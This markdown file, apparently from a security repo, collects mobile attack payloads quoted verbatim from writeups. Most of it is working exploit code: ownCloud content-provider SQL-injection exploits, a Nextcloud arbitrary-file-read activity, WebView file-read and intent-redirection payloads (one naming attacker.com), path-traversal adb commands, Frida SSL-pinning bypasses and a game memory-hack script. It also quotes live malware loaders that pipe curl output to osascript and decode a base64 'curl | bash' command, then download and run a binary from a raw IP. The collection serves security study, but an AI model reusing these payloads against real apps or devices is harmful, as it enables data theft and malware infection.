# Payloads — mobile

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. com.basecamp.bc3 Webview Javascript Injection and JS bridge takeover
- Source: `telegram writeups (verbatim excerpts)`

```
GET /?exfiltration=USER_EMAIL@gmail.com HTTP/2
Host: example.com
....
```

## 2. Access to arbitrary file of the Nextcloud Android app from within the Nextcloud Android app
- Source: `telegram writeups (verbatim excerpts)`

```
public class EvilActivity extends AppCompatActivity {
    private static final String LOG_TAG = EvilActivity.class.getName();

    final static String PRIVATE_URI = "file:///data/user/0/com.nextcloud.client/shared_prefs/com.nextcloud.client_preferences.xml";

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Log.d("heen", "EvilActivity started!");
        setResult(-1, new Intent().setData(Uri.parse(PRIVATE_URI)));
        finish();
    }
}
```

## 3. 🦹 Russia-Based Malware Gangs Are Mimicking DPRK Attack Playbooks
- Source: `telegram writeups (verbatim excerpts)`

```
curl ... -H "api-key: 5190ef1733183a0dc63fb623357f56d6" \
"https://ecnoagen[.]com/dynamic?txd=..." | osascript
```

## 4. 🦹 Russia-Based Malware Gangs Are Mimicking DPRK Attack Playbooks
- Source: `telegram writeups (verbatim excerpts)`

```
echo 'L2Jpbi9iYXNoIC1jICIkKGN1cmwgLWZzU0wgaHR0cDovLzIuMjYuOTcuNjEvU2F5aXBlbSki' | base64 -d | bash
cd $TMPDIR && curl -O http://2.26.97.61/gapi && xattr -c ./gapi && chmod +x ./gapi && ./gapi
```

## 5. GitHub Security Lab (GHSL) Vulnerability Report
- Source: `telegram writeups (verbatim excerpts)`

```
package com.example.test;

import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.util.Log;

public class OwncloudProviderExploit {

    public static String exploit(Context ctx, String columnName, String tableName) throws Exception {
        Uri result = ctx.getContentResolver().insert(Uri.parse("content://org.owncloud/file"), newOwncloudFile());
        ContentValues updateValues = new ContentValues();
        updateValues.put("etag=?,path=(SELECT GROUP_CONCAT(" + columnName + ",'\n') " +
                "FROM " + tableName + ") " +
                "WHERE _id=" + result.getLastPathSegment() + "-- -", "a");
        Log.e("test", "" + ctx.getContentResolver().update(
                result, updateValues, null, null));
        String query = query(ctx, new String[]{"path"},
                "_id=?", new String[]{result.getLastPathSegment()});
        deleteFile(ctx, result.getLastPathSegment());
        return query;
    }

    public static String query(Context ctx, String[] projection, String selection, String[] selectionArgs) throws Exception {
        try (Cursor mCursor = ctx.getContentResolver().query(Uri.parse("content://org.owncloud/file"),
                projection,
                selection,
                selectionArgs,
                null)) {
            if (mCursor == null) {
                Log.e("evil", "mCursor is null");
                return "0";
            }
            StringBuilder output = new StringBuilder();
            while (mCursor.moveToNext()) {
                for (int i = 0; i < mCursor.getColumnCount(); i++) {
                    String column = mCursor.getColumnName(i);
                    String value = mCursor.getString(i);
                    output.append("|").append(column).append(":").append(value);
                }
                output.append("\n");
            }
            return output.toString();
        }
    }

    private static ContentValues newOwncloudFile() throws Exception {
        ContentValues values = new ContentValues();
        values.put("parent", "a");
        values.put("filename", "a");
        values.put("created", "a");
        values.put("modified", "a");
        values.put("modified_at_last_sync_for_data", "a");
        values.put("content_length", "a");
        values.put("content_type", "a");
        values.put("media_path", "a");
        values.put("path", "a");
        values.put("file_owner", "a");
        values.put("last_sync_date", "a");
        values.put("last_sync_date_for_data", "a");
        values.put("etag", "a");
        values.put("share_by_link", "a");
        values.put("shared_via_users", "a");
        values.put("permissions", "a");
        values.put("remote_id", "a");
        values.put("update_thumbnail", "a");
        values.put("is_downloading", "a");
        values.put("etag_in_conflict", "a");
        return values;
    }

    public static String deleteFile(Context ctx, String id) throws Exception {
        ctx.getContentResolver().delete(
                Uri.parse("content://org.owncloud/file/" + id),
                null,
                null
        );
        return "1";
    }
}
```

## 6. GitHub Security Lab (GHSL) Vulnerability Report
- Source: `telegram writeups (verbatim excerpts)`

```
package com.example.test;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.util.Log;

public class OwncloudProviderExploit {

    public static String blindExploit(Context ctx) {
        String output = "";
        String chars = "abcdefghijklmopqrstuvwxyz0123456789";
        while (true) {
            int outputLength = output.length();
            for (int i = 0; i < chars.length(); i++) {
                char candidate = chars.charAt(i);
                String attempt = String.format("%s%c%s", output, candidate, "%");
                try (Cursor mCursor = ctx.getContentResolver().query(
                        Uri.parse("content://org.owncloud/shares"),
                        null,
                        "'a'=? AND (SELECT identity_hash FROM room_master_table) LIKE '" + attempt + "'",
                        new String[]{"a"}, null)) {
                    if (mCursor == null) {
                        Log.e("ProviderHelper", "mCursor is null");
                        return "0";
                    }
                    if (mCursor.getCount() > 0) {
                        output += candidate;
                        Log.i("evil", output);
                        break;
                    }
                }
            }
            if (output.length() == outputLength)
                break;
        }
        return output;
    }

}
```

## 7. Reverse Engineering iOS Apps with Hopper Disassembler
- Source: `telegram writeups (verbatim excerpts)`

```
cd DVIA-v2-extracted/Payload
ls
cd DVIA-v2.app
ls
```

## 8. GitHub Security Lab (GHSL) Vulnerability Report
- Source: `telegram writeups (verbatim excerpts)`

```
adb shell am start -n com.owncloud.android.debug/com.owncloud.android.ui.activity.ReceiveExternalFilesActivity -t "text/plain" -a "android.intent.action.SEND" --eu "android.intent.extra.STREAM" "file:///data/user/0/com.owncloud.android.debug/cache/../shared_prefs/com.owncloud.android.debug_preferences.xml"
```

## 9. Bug Bounty Hunting Using Android: A Mobile Hacker’s Toolkit
- Source: `telegram writeups (verbatim excerpts)`

```
wget -O install-nethunter-termux https://offs.ec/2MceZWr
```

## 10. Exploiting WebView Vulnerabilities: Bypassing SOP to Access Internal App Files
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  onload = () => {
    let x = new XMLHttpRequest();
    x.onload = () => hextree.authCallback(x.responseText.trim());
    x.open("GET", "file:///data/data/io.hextree.attacksurface/files/token.txt");
    x.send();
  };
</script>
```

## 11. Exploiting WebView Vulnerabilities: Bypassing SOP to Access Internal App Files
- Source: `telegram writeups (verbatim excerpts)`

```
@Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Intent intent = new Intent();
        intent.setClassName("io.hextree.attacksurface",
                "io.hextree.attacksurface.webviews.Flag40WebViewsActivity");
        String exploitUrl = "file:///data/data/io.hextree.attacksurface/files/exploit.html";
        intent.putExtra("URL", exploitUrl);
        startActivity(intent);
    }
```

## 12. Beetlebug Android Walkthrough & Basics Android application security
- Source: `telegram writeups (verbatim excerpts)`

```
The original code be like this :
"SELECT * FROM sqliuser WHERE user = '"
when you add your input :
"SELECT * FROM sqliuser WHERE user = 'zz'OR 2=2;"
```

## 13. Your First Android Bug Bounty Report
- Source: `telegram writeups (verbatim excerpts)`

```
The /api/v1/users/{id}/profile endpoint returns full user profile
data — including name, email, phone number, and home address —
based solely on the user ID supplied in the URL path parameter.
The server validates that the requesting user is authenticated
but does not verify that the authenticated user is authorised
to access the requested profile ID.
```

## 14. Your First Android Bug Bounty Report
- Source: `telegram writeups (verbatim excerpts)`

```
headers = {"Authorization": TOKEN_A}
response = requests.get(
    f"{TARGET}/api/v1/users/{VICTIM_ID}/profile",
    headers=headers
)
```

## 15. Your First Android Bug Bounty Report
- Source: `telegram writeups (verbatim excerpts)`

```
On every request to /api/v1/users/{id}/profile, verify that the
authenticated user's ID (extracted from the validated session token)
matches the requested {id} parameter before returning profile data.
```

## 16. Hunting for Firebase Enums in Android Application
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST https://somefirebase-database.firebaseio.com/testing1.json -d
'{"cat": "meow", "dog": "bowbow"}'
```

## 17. Android Game Hacking
- Source: `telegram writeups (verbatim excerpts)`

```
-- options
local scriptName = [=====[Script for QA Pro 1.0.167_development_qa_20220224_10_18]=====]
local scriptVersion = '1.0.0'
local scriptAuthor = 'User'
local startToast = ''
-- 0 - no check; 1 - check package only, 2 - check package and build
local checkTarget = 0
local targetName = [=====[ QA Pro]=====]
local targetPkg = 'com.qa.androidapp'
local targetVersion = [=====[1.0.167_development_qa_20220224_10_18]=====]
local targetBuild = 1000167
-- functions
-- init
gg.require('101.1', 16142)
if startToast ~= '' then startToast = '\\n'..startToast end
gg.toast(scriptName..' v'..scriptVersion..' by '..scriptAuthor..startToast)
if checkTarget ~= 0 then
 local info = gg.getTargetInfo()
 local check = false
 local current = false
 if checkTarget >= 1 then
  check = targetPkg
  current = info.packageName
 end
 if checkTarget >= 2 then
  check = check..' '..targetVersion..' ('..targetBuild..')'
  current = current..' '..info.versionName..' ('..info.versionCode..')'
 end
 if check ~= current then
  gg.alert('This script for "'..targetName..'" ['..check..'].\\nYou select "'..info.label..'" ['..current..'].\\nNow script exit.')
  os.exit()
 end
end
local revert = nil
-- main code
gg.searchNumber("100", gg.TYPE_DWORD, false, gg.SIGN_EQUAL, 0, -1, 0)
gg.processResume()
gg.refineNumber("99", gg.TYPE_DWORD, false, gg.SIGN_EQUAL, 0, -1, 0)
revert = gg.getResults(100, nil, nil, nil, nil, nil, nil, nil, nil)
local t = gg.getResults(100, nil, nil, nil, nil, nil, nil, nil, nil)
for i, v in ipairs(t) do
 if v.flags == gg.TYPE_DWORD then
  v.value = "100"
  v.freeze = true
 end
end
gg.addListItems(t)
t = nil
gg.processResume()
```

## 18. Access of Android protected components via embedded intent | Android App Pentesting
- Source: `telegram writeups (verbatim excerpts)`

```
Intent next = new Intent();
next.setClassName("com.example.app", "com.example.activity.ExampleWebviewActivity");
next.putExtra("extra_url", "javascript://attacker.com/%0aalert(\"Abhishek\")//");
next.putExtra("extra_back_forces_finish", "true");
next.putExtra("extra_title", "1");
next.putExtra("extra_whitelist_urls", "1");
Parcelable[] parcelablesSend = new Parcelable[] { next };
Intent start = new Intent("com.example.splash.action.FORWARD");
start.setClassName("com.example.app", "com.example.activity.SomeActivity");
start.putExtra("com.example.extra.FORWARD_INTENTS", parcelablesSend );
start.setFlags(0);
startActivity(start);
```

## 19. Improper Authentication in Android App
- Source: `telegram writeups (verbatim excerpts)`

```
POST /hub/login HTTP/1.1
Host: api.stage.target.com
Authorization: Basic ZGFzaGlwcGVyXzE5QHRhcmdldC5jb206TGV0bWVpbjEyM0AK
Da-Source: app.android
Content-Type: application/json
Content-Length: 0
Accept-Encoding: gzip, deflate
User-Agent: okhttp/4.9.1
Connection: close
```

## 20. Bypassing iOS Application (17.x) SSL Pinning via Frida
- Source: `telegram writeups (verbatim excerpts)`

```
Interceptor.replace(addr, new NativeCallback(function (trust, result) {
    try { if (result && !result.isNull()) result.writeU32(1); } catch(e) {}
    return 0;
}, 'int', ['pointer', 'pointer']));
```

## 21. Bypassing iOS Application (17.x) SSL Pinning via Frida
- Source: `telegram writeups (verbatim excerpts)`

```
Interceptor.replace(addr, new NativeCallback(function (trust, error) {
    try { if (error && !error.isNull()) error.writePointer(ptr("0x0")); } catch(e) {}
    return 1;
}, 'bool', ['pointer', 'pointer']));
```

## 22. Bypassing iOS Application (17.x) SSL Pinning via Frida
- Source: `telegram writeups (verbatim excerpts)`

```
var cb = new NativeCallback(function (ssl, out_alert) { return 0; }, 'int', ['pointer', 'pointer']);
Interceptor.attach(addr, { onEnter: function (args) { args[2] = cb; } });
```
